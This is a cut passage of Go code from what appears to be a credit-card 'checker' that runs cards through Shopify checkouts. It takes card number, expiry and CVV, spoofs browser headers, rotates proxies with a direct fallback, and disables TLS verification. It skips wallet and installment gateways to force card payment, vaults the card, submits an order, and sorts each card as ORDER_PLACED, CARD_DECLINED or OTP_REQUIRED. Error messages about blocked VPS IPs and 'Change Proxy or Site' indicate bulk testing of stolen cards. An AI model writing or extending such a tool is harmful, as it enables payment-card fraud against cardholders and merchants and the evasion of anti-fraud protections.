		errList, _ := errs.([]interface{})
		msgs := make([]string, 0)
		for _, e := range errList {
			if em, ok := e.(map[string]interface{}); ok {
				msgs = append(msgs, fmt.Sprintf("%v", em["message"]))
			}
		}
		return CheckResult{false, "GraphQL Error: " + strings.Join(msgs, "; "), gateway, totalPrice, currency, ourl, nil}
	}

	data := navMap(propResp, "data", "session", "negotiate")
	if data == nil {
		return CheckResult{false, "No negotiate in response", gateway, totalPrice, currency, ourl, nil}
	}
	result := navMap(data, "result")
	if result == nil {
		return CheckResult{false, "No result in negotiate", gateway, totalPrice, currency, ourl, nil}
	}
	resultType := fmt.Sprintf("%v", result["__typename"])
	switch resultType {
	case "CheckpointDenied":
		return CheckResult{false, "Checkpoint Denied", gateway, totalPrice, currency, ourl, nil}
	case "Throttled":
		return CheckResult{false, "Throttled", gateway, totalPrice, currency, ourl, nil}
	case "NegotiationResultFailed":
		return CheckResult{false, "Negotiation failed", gateway, totalPrice, currency, ourl, nil}
	}

	if newQT := fmt.Sprintf("%v", result["queueToken"]); newQT != "" && newQT != "<nil>" {
		queueToken = newQT
		proposalVars["queueToken"] = queueToken
	}

	checkpointData := ""
	if cd := fmt.Sprintf("%v", result["checkpointData"]); cd != "" && cd != "<nil>" {
		checkpointData = cd
	}

	sellerProp := navMap(result, "sellerProposal")
	if sellerProp == nil {
		return CheckResult{false, "Seller proposal null", gateway, totalPrice, currency, ourl, nil}
	}
	if tfv := fmt.Sprintf("%v", sellerProp["transformerFingerprintV2"]); tfv != "" && tfv != "<nil>" {
		proposalVars["transformerFingerprintV2"] = tfv
	}

	paymentLines := navSlice(sellerProp, "payment", "availablePaymentLines")
	paymentIdentifier := ""
	isNonCardGateway := func(name, id string) bool {
		chk := strings.ToLower(name + " " + id)
		for _, kw := range []string{
			"paypal", "google_pay", "googlepay", "shop_pay", "shoppay", "shop pay",
			"shopify_installments", "klarna", "afterpay", "afterpay_clearpay", "clearpay",
			"sezzle", "affirm", "zip", "laybuy", "amazon_pay", "amazon pay",
			"apple_pay", "applepay",
		} {
			if strings.Contains(chk, kw) {
				return true
			}
		}
		return false
	}
	fallbackPayID, fallbackGW := "", ""
	for _, pl := range paymentLines {
		pm := navMap(pl, "paymentMethod")
		if pm == nil {
			continue
		}
		id := fmt.Sprintf("%v", pm["paymentMethodIdentifier"])
		name := fmt.Sprintf("%v", pm["name"])
		disp := fmt.Sprintf("%v", pm["extensibilityDisplayName"])
		if disp == "<nil>" || disp == "" {
			disp = name
		}
		if id == "" || id == "<nil>" {
			continue
		}
		if isNonCardGateway(disp, id) {
			if fallbackPayID == "" {
				fallbackPayID = id
				if disp != "" && disp != "<nil>" {
					fallbackGW = disp
				} else if name != "" && name != "<nil>" {
					fallbackGW = name
				}
			}
			continue
		}
		paymentIdentifier = id
		if disp != "" && disp != "<nil>" {
			gateway = disp
		} else if name != "" && name != "<nil>" {
			gateway = name
		}
		break
	}
	if paymentIdentifier == "" && fallbackPayID != "" {
		paymentIdentifier = fallbackPayID
		gateway = fallbackGW
	}
	if paymentIdentifier == "" {
		return CheckResult{false, "No payment method available", gateway, totalPrice, currency, ourl, nil}
	}

	runningTotal := "0.00"
	if rt := navMap(sellerProp, "runningTotal", "value"); rt != nil {
		runningTotal = fmt.Sprintf("%v", rt["amount"])
	}
	taxAmount := "0"
	if ta := navMap(sellerProp, "tax", "totalTaxAmount", "value"); ta != nil {
		taxAmount = fmt.Sprintf("%v", ta["amount"])
	}
	shippingAmount := "0"
	deliveryStrategy := ""
	if dlLines := navSlice(sellerProp, "delivery", "deliveryLines"); len(dlLines) > 0 {
		dlLine := navMap(dlLines[0])
		if dlLine != nil {
			strategies := navSlice(dlLine, "availableDeliveryStrategies")
			if len(strategies) > 0 {
				strat := navMap(strategies[0])
				if strat != nil {
					deliveryStrategy = fmt.Sprintf("%v", strat["handle"])
					if amt := navMap(strat, "amount", "value"); amt != nil {
						shippingAmount = fmt.Sprintf("%v", amt["amount"])
					}
				}
			}
		}
	}

	if rt, err2 := strconv.ParseFloat(runningTotal, 64); err2 == nil {
		ship, _ := strconv.ParseFloat(shippingAmount, 64)
		tax, _ := strconv.ParseFloat(taxAmount, 64)
		totalPrice = fmt.Sprintf("%.2f", rt+ship+tax)
	}

	deliveryVars := deepCopyMap(proposalVars)
	if !requiresShipping {
		deliveryVars["delivery"] = map[string]interface{}{
			"deliveryLines": []interface{}{map[string]interface{}{
				"selectedDeliveryStrategy": map[string]interface{}{
					"deliveryStrategyMatchingConditions": map[string]interface{}{
						"estimatedTimeInTransit": map[string]interface{}{"any": true},
						"shipments":              map[string]interface{}{"any": true},
					},
					"options": map[string]interface{}{},
				},
				"targetMerchandiseLines": map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": stableID}}},
				"deliveryMethodTypes":    []string{"NONE"},
				"expectedTotalPrice":     map[string]interface{}{"any": true},
				"destinationChanged":     true,
			}},
			"noDeliveryRequired":            []interface{}{},
			"useProgressiveRates":           false,
			"prefetchShippingRatesStrategy": nil,
			"supportsSplitShipping":         true,
		}
	} else {
		if dl, ok := deliveryVars["delivery"].(map[string]interface{}); ok {
			if dlLines, ok := dl["deliveryLines"].([]interface{}); ok && len(dlLines) > 0 {
				if dlLine, ok := dlLines[0].(map[string]interface{}); ok {
					dlLine["selectedDeliveryStrategy"] = map[string]interface{}{
						"deliveryStrategyByHandle": map[string]interface{}{
							"handle":           deliveryStrategy,
							"customDeliveryRate": false,
						},
						"options": map[string]interface{}{},
					}
					dlLine["targetMerchandiseLines"] = map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": stableID}}}
					dlLine["expectedTotalPrice"] = map[string]interface{}{"value": map[string]interface{}{"amount": shippingAmount, "currencyCode": currency}}
					dlLine["destinationChanged"] = false
				}
			}
		}
	}
	deliveryVars["payment"].(map[string]interface{})["billingAddress"] = map[string]interface{}{
		"streetAddress": map[string]interface{}{
			"address1": addr.Address1, "address2": "", "city": addr.City,
			"countryCode": addr.CountryCode, "postalCode": addr.PostalCode,
			"firstName": firstName, "lastName": lastName,
			"zoneCode": addr.ZoneCode, "phone": addr.Phone,
		},
	}
	if taxes, ok := deliveryVars["taxes"].(map[string]interface{}); ok {
		if pt, ok := taxes["proposedTotalAmount"].(map[string]interface{}); ok {
			if val, ok := pt["value"].(map[string]interface{}); ok {
				val["amount"] = taxAmount
			}
		}
	}

	deliveryBody := map[string]interface{}{
		"id":            opIDProposal,
		"variables":     deliveryVars,
		"operationName": "Proposal",
	}
	_, delivRespText, _ := doGQLRequest(client, gqlURL, map[string]string{"operationName": "Proposal"}, gqlHeaders, deliveryBody)
	if delivRespText != "" {
		var d2 map[string]interface{}
		if json.Unmarshal([]byte(delivRespText), &d2) == nil {
			r2 := navMap(d2, "data", "session", "negotiate", "result")
			if r2 != nil {
				if newQT := fmt.Sprintf("%v", r2["queueToken"]); newQT != "" && newQT != "<nil>" {
					queueToken = newQT
					proposalVars["queueToken"] = queueToken
					deliveryVars["queueToken"] = queueToken
				}
				sp2 := navMap(r2, "sellerProposal")
				if sp2 != nil {
					if tfv := fmt.Sprintf("%v", sp2["transformerFingerprintV2"]); tfv != "" && tfv != "<nil>" {
						deliveryVars["transformerFingerprintV2"] = tfv
						proposalVars["transformerFingerprintV2"] = tfv
					}
				}
			}
		}
		if newSST := extractBetween(delivRespText, `"sessionToken":"`, `"`); newSST != "" {
			sst = newSST
			gqlHeaders["x-checkout-one-session-token"] = sst
		}
		if deliveryStrategy == "" {
			if m := regexp.MustCompile(`"selectedDeliveryStrategy"\s*:\s*\{"handle"\s*:\s*"([^"]+)"\s*,\s*"__typename"\s*:\s*"CompleteDeliveryStrategy"`).FindStringSubmatch(delivRespText); len(m) > 1 {
				deliveryStrategy = m[1]
			}
		}
		if deliveryStrategy == "" {
			if m := regexp.MustCompile(`"handle"\s*:\s*"([a-f0-9]{32}-[a-f0-9]{32})"`).FindStringSubmatch(delivRespText); len(m) > 1 {
				deliveryStrategy = m[1]
			}
		}
		if deliveryStrategy == "" {
			if m := regexp.MustCompile(`"signedHandle"\s*:\s*"([^"]+)"`).FindStringSubmatch(delivRespText); len(m) > 1 {
				deliveryStrategy = m[1]
			}
		}
	}

	// Vault card
	monthInt, _ := strconv.Atoi(mes)
	yearInt, _ := strconv.Atoi(ano)
	pciScope := vaultDomain
	if pciScope == "" {
		pciScope = parseHostname(ourl)
	}
	pciEndpoint := vaultURL
	if pciEndpoint == "" {
		pciEndpoint = "https://checkout.pci.shopifyinc.com/sessions"
	}
	pciHost := "checkout.pci.shopifyinc.com"
	if pu, perr := url.Parse(pciEndpoint); perr == nil && pu.Host != "" {
		pciHost = pu.Host
	}

	vaultPayload := map[string]interface{}{
		"credit_card": map[string]interface{}{
			"number":             cc,
			"month":              monthInt,
			"year":               yearInt,
			"verification_value": cvv,
			"start_month":        nil,
			"start_year":         nil,
			"issue_number":       "",
			"name":               firstName + " " + lastName,
		},
		"payment_session_scope": pciScope,
	}
	vaultPayloadBytes, _ := json.Marshal(vaultPayload)
	vaultBuildID := buildID
	if vaultBuildID == "" {
		vaultBuildID = "a8e4a94"
	}
	vaultReferer := "https://" + pciHost + "/build/" + vaultBuildID + "/number-ltr.html?identifier=&locationURL="

	vaultHeaders := map[string]string{
		"content-type":                                       "application/json",
		"accept":                                             "application/json",
		"accept-language":                                    acceptLang,
		"origin":                                             "https://" + pciHost,
		"referer":                                            vaultReferer,
		"user-agent":                                         ua.UA,
		"sec-fetch-dest":                                     "empty",
		"sec-fetch-mode":                                     "cors",
		"sec-fetch-site":                                     "same-origin",
		"sec-fetch-storage-access":                           "active",
	}
	if ua.ChUA != "" {
		vaultHeaders["sec-ch-ua"] = ua.ChUA
		vaultHeaders["sec-ch-ua-mobile"] = ua.ChMobile
		vaultHeaders["sec-ch-ua-platform"] = ua.ChPlatform
	}
	if identSig != "" {
		vaultHeaders["shopify-identification-signature"] = identSig
		vaultHeaders["x-checkout-cardsink-caller-identification-signature"] = identSig
	}

	vaultJar, _ := cookiejar.New(nil)
	vaultTransport := &http.Transport{
		TLSHandshakeTimeout:   8 * time.Second,
		ResponseHeaderTimeout: 12 * time.Second,
		TLSClientConfig:       &tls.Config{InsecureSkipVerify: true},
		DialContext: (&net.Dialer{
			Timeout:   8 * time.Second,
			KeepAlive: 30 * time.Second,
		}).DialContext,
		MaxIdleConns:        500,
		MaxIdleConnsPerHost: 200,
		MaxConnsPerHost:     0,
		IdleConnTimeout:     60 * time.Second,
	}
	if proxyURL != "" {
		if pu, perr := url.Parse(proxyURL); perr == nil {
			vaultTransport.Proxy = http.ProxyURL(pu)
		}
	}
	vaultClient := &http.Client{
		Timeout:   time.Duration(vaultTimeoutSec) * time.Second,
		Jar:       vaultJar,
		Transport: vaultTransport,
	}

	if cfReq, cfErr := http.NewRequest("GET", "https://"+pciHost+"/dist/card_fields.js", nil); cfErr == nil {
		cfReq.Header.Set("accept", "*/*")
		cfReq.Header.Set("accept-language", "en-US,en;q=0.9")
		cfReq.Header.Set("referer", ourl)
		cfReq.Header.Set("user-agent", ua.UA)
		cfReq.Header.Set("sec-fetch-dest", "script")
		cfReq.Header.Set("sec-fetch-mode", "no-cors")
		cfReq.Header.Set("sec-fetch-site", "cross-site")
		if ua.ChUA != "" {
			cfReq.Header.Set("sec-ch-ua", ua.ChUA)
			cfReq.Header.Set("sec-ch-ua-mobile", ua.ChMobile)
			cfReq.Header.Set("sec-ch-ua-platform", ua.ChPlatform)
		}
		if cfResp, cfRErr := vaultClient.Do(cfReq); cfRErr == nil {
			io.Copy(io.Discard, cfResp.Body)
			cfResp.Body.Close()
		}
	}

	extractVaultToken := func(body []byte) string {
		var td map[string]interface{}
		if json.Unmarshal(body, &td) == nil {
			for _, key := range []string{"id", "token", "payment_token", "payment_session_id", "session_id"} {
				if v := fmt.Sprintf("%v", td[key]); v != "" && v != "<nil>" && v != "null" {
					return v
				}
			}
			if dataMap, ok := td["data"].(map[string]interface{}); ok {
				if v := fmt.Sprintf("%v", dataMap["id"]); v != "" && v != "<nil>" && v != "null" {
					return v
				}
			}
		}
		for _, pat := range []string{
			`"id"\s*:\s*"([^"]+)"`,
			`"token"\s*:\s*"([^"]+)"`,
			`"payment_session_id"\s*:\s*"([^"]+)"`,
			`"session_id"\s*:\s*"([^"]+)"`,
		} {
			if m := regexp.MustCompile(pat).FindSubmatch(body); len(m) > 1 {
				return string(m[1])
			}
		}
		return ""
	}

	vaultAttempt := 0
	doVault := func() (string, error) {
		vaultAttempt++
		pciSemaphore <- struct{}{}
		defer func() { <-pciSemaphore }()

		req, _ := http.NewRequest("POST", pciEndpoint, bytes.NewReader(vaultPayloadBytes))
		headerOrder := []string{
			"content-type", "accept", "accept-language",
			"sec-ch-ua", "sec-ch-ua-mobile", "sec-ch-ua-platform",
			"origin", "referer", "user-agent",
			"sec-fetch-dest", "sec-fetch-mode", "sec-fetch-site", "sec-fetch-storage-access",
			"shopify-identification-signature", "x-checkout-cardsink-caller-identification-signature",
		}
		for _, k := range headerOrder {
			if v, ok := vaultHeaders[k]; ok {
				req.Header.Set(k, v)
			}
		}
		resp, err := vaultClient.Do(req)
		if err != nil {
			errStr := err.Error()
			errKind := "CONN_ERR"
			switch {
			case strings.Contains(errStr, "Payment Required") || strings.Contains(errStr, "402"):
				errKind = "PROXY_402_EXHAUSTED"
			case strings.Contains(errStr, "Authentication Required") || strings.Contains(errStr, "407"):
				errKind = "PROXY_AUTH_FAIL"
			case strings.Contains(errStr, "timeout") || strings.Contains(errStr, "i/o timeout"):
				errKind = "TIMEOUT"
			case strings.Contains(errStr, "connection refused"):
				errKind = "CONN_REFUSED"
			case strings.Contains(errStr, "no such host"):
				errKind = "DNS_FAIL"
			case strings.Contains(errStr, "proxyconnect"):
				errKind = "PROXY_CONNECT_FAIL"
			}
			return "", fmt.Errorf("%s: %s", errKind, errStr)
		}
		defer resp.Body.Close()
		body, _ := io.ReadAll(resp.Body)
		preview := string(body)
		if len(preview) > 500 {
			preview = preview[:500]
		}
		if resp.StatusCode == 429 {
			return "", fmt.Errorf("RATE_LIMITED_429 body=%s", preview)
		}
		if resp.StatusCode == 403 {
			return "", fmt.Errorf("CF_403_FORBIDDEN body=%s", preview)
		}
		id := extractVaultToken(body)
		if id == "" {
			return "", fmt.Errorf("NO_TOKEN status=%d body=%s", resp.StatusCode, preview)
		}
		return id, nil
	}

	token := ""
	var vaultErr error
	for attempt := 0; attempt < 3; attempt++ {
		token, vaultErr = doVault()
		if token != "" {
			break
		}
		if vaultErr != nil {
			errStr := vaultErr.Error()
			sleepMs := 500 + attempt*400
			if strings.Contains(errStr, "RATE_LIMITED") {
				sleepMs = 800 + attempt*600
			} else if strings.Contains(errStr, "CF_403") {
				sleepMs = 1000 + attempt*800
			}
			time.Sleep(time.Duration(sleepMs) * time.Millisecond)
		}
	}

	if token == "" && vaultErr != nil && proxyURL != "" {
		directJar, _ := cookiejar.New(nil)
		directTransport := &http.Transport{
			Proxy:                 nil,
			TLSHandshakeTimeout:   10 * time.Second,
			ResponseHeaderTimeout: 15 * time.Second,
			TLSClientConfig:       &tls.Config{InsecureSkipVerify: true},
			DialContext: (&net.Dialer{
				Timeout:   10 * time.Second,
				KeepAlive: 30 * time.Second,
			}).DialContext,
			MaxIdleConns:        200,
			MaxIdleConnsPerHost: 100,
			MaxConnsPerHost:     0,
			IdleConnTimeout:     60 * time.Second,
		}
		directVaultClient := &http.Client{
			Timeout:   time.Duration(vaultTimeoutSec) * time.Second,
			Jar:       directJar,
			Transport: directTransport,
		}
		if cfReq2, e2 := http.NewRequest("GET", "https://"+pciHost+"/dist/card_fields.js", nil); e2 == nil {
			cfReq2.Header.Set("accept", "*/*")
			cfReq2.Header.Set("user-agent", ua.UA)
			cfReq2.Header.Set("referer", ourl)
			cfReq2.Header.Set("sec-fetch-site", "cross-site")
			cfReq2.Header.Set("sec-fetch-mode", "no-cors")
			if cr2, crErr := directVaultClient.Do(cfReq2); crErr == nil {
				io.Copy(io.Discard, cr2.Body)
				cr2.Body.Close()
			}
		}
		oldClient := vaultClient
		vaultClient = directVaultClient
		for attempt := 0; attempt < 3; attempt++ {
			token, vaultErr = doVault()
			if token != "" {
				break
			}
			time.Sleep(time.Duration(600+attempt*500) * time.Millisecond)
		}
		vaultClient = oldClient
	}

	if token == "" {
		errMsg := "Unable to get payment token"
		if vaultErr != nil {
			raw := vaultErr.Error()
			switch {
			case strings.Contains(raw, "CF_403"):
				errMsg = "Vault: CF 403 Forbidden (VPS IP blocked)"
			case strings.Contains(raw, "RATE_LIMITED_429"):
				errMsg = "Vault: Rate Limited (429)"
			case strings.Contains(raw, "PROXY_402"):
				errMsg = "Vault: Proxy out of quota (402)"
			case strings.Contains(raw, "TIMEOUT"):
				errMsg = "Vault: Connection Timeout"
			case strings.Contains(raw, "PROXY_CONNECT_FAIL"):
				errMsg = "Vault: Proxy connect failed"
			case strings.Contains(raw, "NO_TOKEN"):
				errMsg = "Vault: No token in response"
			default:
				raw = strings.ReplaceAll(raw, "<", "(")
				raw = strings.ReplaceAll(raw, ">", ")")
				errMsg = "Vault: " + raw
			}
		}
		return CheckResult{false, errMsg, gateway, totalPrice, currency, ourl, nil}
	}

	// Submit mutation
	var submitDelivery interface{}
	if !requiresShipping {
		submitDelivery = map[string]interface{}{
			"deliveryLines": []interface{}{map[string]interface{}{
				"selectedDeliveryStrategy": map[string]interface{}{
					"deliveryStrategyMatchingConditions": map[string]interface{}{
						"estimatedTimeInTransit": map[string]interface{}{"any": true},
						"shipments":              map[string]interface{}{"any": true},
					},
					"options": map[string]interface{}{},
				},
				"targetMerchandiseLines": map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": stableID}}},
				"deliveryMethodTypes":    []string{"NONE"},
				"expectedTotalPrice":     map[string]interface{}{"any": true},
				"destinationChanged":     true,
			}},
			"noDeliveryRequired":            []interface{}{},
			"useProgressiveRates":           false,
			"prefetchShippingRatesStrategy": nil,
			"supportsSplitShipping":         true,
		}
	} else {
		submitDelivery = map[string]interface{}{
			"deliveryLines": []interface{}{map[string]interface{}{
				"destination": map[string]interface{}{
					"streetAddress": map[string]interface{}{
						"address1": addr.Address1, "address2": "", "city": addr.City,
						"countryCode": addr.CountryCode, "postalCode": addr.PostalCode,
						"firstName": firstName, "lastName": lastName,
						"zoneCode": addr.ZoneCode, "phone": addr.Phone,
					},
				},
				"selectedDeliveryStrategy": map[string]interface{}{
					"deliveryStrategyByHandle": map[string]interface{}{
						"handle":           deliveryStrategy,
						"customDeliveryRate": false,
					},
					"options": map[string]interface{}{"phone": addr.Phone},
				},
				"targetMerchandiseLines": map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": stableID}}},
				"deliveryMethodTypes":    []string{"SHIPPING"},
				"expectedTotalPrice":     map[string]interface{}{"value": map[string]interface{}{"amount": shippingAmount, "currencyCode": currency}},
				"destinationChanged":     false,
			}},
			"noDeliveryRequired":            []interface{}{},
			"useProgressiveRates":           true,
			"prefetchShippingRatesStrategy": nil,
			"supportsSplitShipping":         true,
		}
	}

	submitVars := map[string]interface{}{
		"input": map[string]interface{}{
			"sessionInput":         map[string]interface{}{"sessionToken": sst},
			"queueToken":           queueToken,
			"discounts":            map[string]interface{}{"lines": []interface{}{}, "acceptUnexpectedDiscounts": true},
			"delivery":             submitDelivery,
			"deliveryExpectations": map[string]interface{}{"deliveryExpectationLines": []interface{}{}},
			"merchandise":          map[string]interface{}{"merchandiseLines": merchandiseLines},
			"memberships":          map[string]interface{}{"memberships": []interface{}{}},
			"poNumber":             nil,
			"payment": map[string]interface{}{
				"totalAmount": map[string]interface{}{"any": true},
				"paymentLines": []interface{}{map[string]interface{}{
					"paymentMethod": map[string]interface{}{
						"directPaymentMethod": map[string]interface{}{
							"paymentMethodIdentifier": paymentIdentifier,
							"sessionId":               token,
							"billingAddress": map[string]interface{}{
								"streetAddress": map[string]interface{}{
									"address1": addr.Address1, "address2": "", "city": addr.City,
									"countryCode": addr.CountryCode, "postalCode": addr.PostalCode,
									"firstName": firstName, "lastName": lastName,
									"zoneCode": addr.ZoneCode, "phone": addr.Phone,
								},
							},
							"cardSource": nil,
						},
					},
					"amount": map[string]interface{}{"any": true},
					"dueAt":  nil,
				}},
				"billingAddress": map[string]interface{}{
					"streetAddress": map[string]interface{}{
						"address1": addr.Address1, "address2": "", "city": addr.City,
						"countryCode": addr.CountryCode, "postalCode": addr.PostalCode,
						"firstName": firstName, "lastName": lastName,
						"zoneCode": addr.ZoneCode, "phone": addr.Phone,
					},
				},
			},
			"buyerIdentity": map[string]interface{}{
				"customer":          map[string]interface{}{"presentmentCurrency": currency, "countryCode": addr.CountryCode},
				"email":             email, "emailChanged": false,
				"phoneCountryCode":  addr.CountryCode,
				"marketingConsent":  []interface{}{map[string]interface{}{"email": map[string]interface{}{"value": email}}},
				"shopPayOptInPhone": map[string]interface{}{"number": addr.Phone, "countryCode": addr.CountryCode},
				"rememberMe":        false,
			},
			"taxes": map[string]interface{}{
				"proposedAllocations":           nil,
				"proposedTotalAmount":           map[string]interface{}{"value": map[string]interface{}{"amount": taxAmount, "currencyCode": currency}},
				"proposedTotalIncludedAmount":   nil,
				"proposedMixedStateTotalAmount": nil,
				"proposedExemptions":            []interface{}{},
			},
			"tip":                  map[string]interface{}{"tipLines": []interface{}{}},
			"note":                 map[string]interface{}{"message": nil, "customAttributes": []interface{}{}},
			"localizationExtension": map[string]interface{}{"fields": []interface{}{}},
			"nonNegotiableTerms":   nil,
			"optionalDuties":       map[string]interface{}{"buyerRefusesDuties": false},
			"scriptFingerprint": map[string]interface{}{
				"signature": nil, "signatureUuid": nil,
				"lineItemScriptChanges": []interface{}{}, "paymentScriptChanges": []interface{}{},
				"shippingScriptChanges": []interface{}{},
			},
			"cartMetafields": []interface{}{},
		},
		"attemptToken": attemptToken,
		"metafields":   []interface{}{},
		"analytics":    map[string]interface{}{"requestUrl": checkoutFinalURL, "pageId": generatePageID()},
	}

	if checkpointData != "" {
		if inp, ok := submitVars["input"].(map[string]interface{}); ok {
			inp["checkpointData"] = checkpointData
		}
	}

	submitBody := map[string]interface{}{
		"id":            opIDSubmitForCompletion,
		"variables":     submitVars,
		"operationName": "SubmitForCompletion",
	}

	_, submitText, err := doGQLRequest(client, gqlURL, map[string]string{"operationName": "SubmitForCompletion"}, gqlHeaders, submitBody)
	if err != nil {
		return CheckResult{false, "Submit error: " + err.Error(), gateway, totalPrice, currency, ourl, nil}
	}
	if isCaptchaRequired(submitText) {
		return CheckResult{false, "CARD_DECLINED", gateway, totalPrice, currency, ourl, nil}
	}

	var submitResp map[string]interface{}
	if json.Unmarshal([]byte(submitText), &submitResp) != nil {
		return CheckResult{false, extractCleanResponse(submitText), gateway, totalPrice, currency, ourl, nil}
	}
	submitResult := navMap(submitResp, "data", "submitForCompletion")
	if submitResult == nil {
		return CheckResult{false, extractCleanResponse(submitText), gateway, totalPrice, currency, ourl, nil}
	}

	typeName := fmt.Sprintf("%v", submitResult["__typename"])
	switch typeName {
	case "SubmitSuccess", "SubmitAlreadyAccepted", "SubmittedForCompletion", "SubmitSuccessWithReceipt":
		receiptRaw := navMap(submitResult, "receipt")
		if receiptRaw == nil || len(receiptRaw) == 0 {
			return CheckResult{false, "SubmitSuccess but no receipt", gateway, totalPrice, currency, ourl, nil}
		}
		recTypeName := fmt.Sprintf("%v", receiptRaw["__typename"])
		if recTypeName == "ProcessedReceipt" {
			if po := navMap(receiptRaw, "purchaseOrder"); po != nil {
				if tp := navMap(po, "totalAmountToPay"); tp != nil {
					if a := fmt.Sprintf("%v", tp["amount"]); a != "" && a != "<nil>" {
						totalPrice = a
					}
					if c := fmt.Sprintf("%v", tp["currencyCode"]); c != "" && c != "<nil>" {
						currency = c
					}
				}
			}
			return CheckResult{true, "ORDER_PLACED", gateway, totalPrice, currency, ourl, nil}
		}
		receiptID := fmt.Sprintf("%v", receiptRaw["id"])
		if receiptID == "" || receiptID == "<nil>" {
			return CheckResult{false, "No receipt ID", gateway, totalPrice, currency, ourl, nil}
		}

		pollBodyMap := map[string]interface{}{
			"id":            opIDPollForReceipt,
			"variables":     map[string]interface{}{"receiptId": receiptID, "sessionToken": sst},
			"operationName": "PollForReceipt",
		}
		time.Sleep(1 * time.Second)
		var lastPollText string
		for poll := 0; poll < 4; poll++ {
			_, pollText, _ := doGQLRequest(client, gqlURL, map[string]string{"operationName": "PollForReceipt"}, gqlHeaders, pollBodyMap)
			lastPollText = pollText
			if isCaptchaRequired(pollText) {
				return CheckResult{true, "CARD_DECLINED", gateway, totalPrice, currency, ourl, nil}
			}
			var pollResp map[string]interface{}
			if json.Unmarshal([]byte(pollText), &pollResp) != nil {
				time.Sleep(1 * time.Second)
				continue
			}
			rec := navMap(pollResp, "data", "receipt")
			if rec == nil {
				if strings.Contains(pollText, "WaitingReceipt") {
					time.Sleep(1 * time.Second)
					continue
				}
				break
			}
			recType := fmt.Sprintf("%v", rec["__typename"])
			switch recType {
			case "ProcessedReceipt":
				if po := navMap(rec, "purchaseOrder"); po != nil {
					if tp := navMap(po, "totalAmountToPay"); tp != nil {
						if a := fmt.Sprintf("%v", tp["amount"]); a != "" && a != "<nil>" {
							totalPrice = a
						}
						if c := fmt.Sprintf("%v", tp["currencyCode"]); c != "" && c != "<nil>" {
							currency = c
						}
					}
				}
				return CheckResult{true, "ORDER_PLACED", gateway, totalPrice, currency, ourl, nil}
			case "FailedReceipt":
				if pe := navMap(rec, "processingError"); pe != nil {
					errType := fmt.Sprintf("%v", pe["__typename"])
					if errType == "PaymentFailed" {
						code := fmt.Sprintf("%v", pe["code"])
						msg := fmt.Sprintf("%v", pe["messageUntranslated"])
						if (code == "GENERIC_ERROR" || code == "PAYMENT_FAILED" || code == "<nil>" || code == "") && msg != "" && msg != "<nil>" {
							return CheckResult{true, sanitizeMsg(extractCleanResponse(msg)), gateway, totalPrice, currency, ourl, nil}
						}
						if code != "" && code != "<nil>" {
							return CheckResult{true, sanitizeMsg(extractCleanResponse(code)), gateway, totalPrice, currency, ourl, nil}
						}
					}
					code := fmt.Sprintf("%v", pe["code"])
					if code != "" && code != "<nil>" {
						return CheckResult{true, sanitizeMsg(extractCleanResponse(code)), gateway, totalPrice, currency, ourl, nil}
					}
				}
				return CheckResult{true, "CARD_DECLINED", gateway, totalPrice, currency, ourl, nil}
			case "ActionRequiredReceipt":
				return CheckResult{true, "OTP_REQUIRED", gateway, totalPrice, currency, ourl, nil}
			case "ProcessingReceipt", "WaitingReceipt":
				time.Sleep(1 * time.Second)
				continue
			}
			if !strings.Contains(recType, "Waiting") && !strings.Contains(recType, "Processing") {
				break
			}
		}

		if isCaptchaRequired(lastPollText) {
			return CheckResult{true, "CARD_DECLINED", gateway, totalPrice, currency, ourl, nil}
		}
		if strings.Contains(lastPollText, "WaitingReceipt") {
			return CheckResult{false, "Change Proxy or Site", gateway, totalPrice, currency, ourl, nil}
		}
		if strings.Contains(lastPollText, "shopify_payments") {
			return CheckResult{true, "ORDER_PLACED", gateway, totalPrice, currency, ourl, nil}
		}
		var lastPollJ map[string]interface{}
		if json.Unmarshal([]byte(lastPollText), &lastPollJ) == nil {
			if peCode := navMap(lastPollJ, "data", "receipt", "processingError"); peCode != nil {
				if c := fmt.Sprintf("%v", peCode["code"]); c != "" && c != "<nil>" {
					return CheckResult{true, sanitizeMsg(extractCleanResponse(c)), gateway, totalPrice, currency, ourl, nil}
				}
			}
			return CheckResult{true, "MISMATCHED_BILL", gateway, totalPrice, currency, ourl, nil}
		}
		lastLower := strings.ToLower(lastPollText)
		rawCode := extractBetween(lastPollText, `{"code":"`, `"`)
		if strings.Contains(lastLower, "actionreq") || strings.Contains(lastLower, "action_required") {
			return CheckResult{true, "OTP_REQUIRED", gateway, totalPrice, currency, ourl, nil}
		} else if strings.Contains(lastLower, "processedreceipt") {
			return CheckResult{true, "ORDER_PLACED", gateway, totalPrice, currency, ourl, nil}
		} else if strings.Contains(lastLower, "failedreceipt") || strings.Contains(lastLower, "declined") {
			if rawCode != "" {
				return CheckResult{true, sanitizeMsg(extractCleanResponse(rawCode)), gateway, totalPrice, currency, ourl, nil}
			}
			return CheckResult{true, "CARD_DECLINED", gateway, totalPrice, currency, ourl, nil}
		}
		return CheckResult{false, "CARD_DECLINED", gateway, totalPrice, currency, ourl, nil}

	case "SubmitFailed":
		reason := fmt.Sprintf("%v", submitResult["reason"])
		reasonLower := strings.ToLower(reason)
		sfDeliveryChanged := strings.Contains(reasonLower, "delivery details may have changed") ||
			strings.Contains(reasonLower, "delivery has changed") ||
			strings.Contains(reasonLower, "delivery_delivery_line_detail") ||
			strings.Contains(reasonLower, "delivery line")
		if sfDeliveryChanged && !deliveryRetried {
			deliveryRetried = true
			sfCopy := deepCopyMap(submitVars)
			sfData := map[string]interface{}{"id": opIDSubmitForCompletion, "variables": sfCopy, "operationName": "SubmitForCompletion"}
			_, sfTxt, _ := doGQLRequest(client, gqlURL, map[string]string{"operationName": "SubmitForCompletion"}, gqlHeaders, sfData)
			if sfTxt != "" {
				var sfJ map[string]interface{}
				if json.Unmarshal([]byte(sfTxt), &sfJ) == nil {
					if sfR := navMap(sfJ, "data", "submitForCompletion"); sfR != nil {
						sfT := fmt.Sprintf("%v", sfR["__typename"])
						if sfT == "SubmitSuccess" || sfT == "SubmitAlreadyAccepted" || sfT == "SubmittedForCompletion" || sfT == "SubmitSuccessWithReceipt" {
							out := evalRetrySubmit(sfR, client, gqlURL, gqlHeaders, sst, gateway, totalPrice, currency)
							out.Site = ourl
							return out
						}
					}
				}
			}
		}
		return CheckResult{false, extractCleanResponse(reason), gateway, totalPrice, currency, ourl, nil}

	case "SubmitRejected":
		errs := navSlice(submitResult, "errors")
		firstCode := ""
		firstMsg := ""
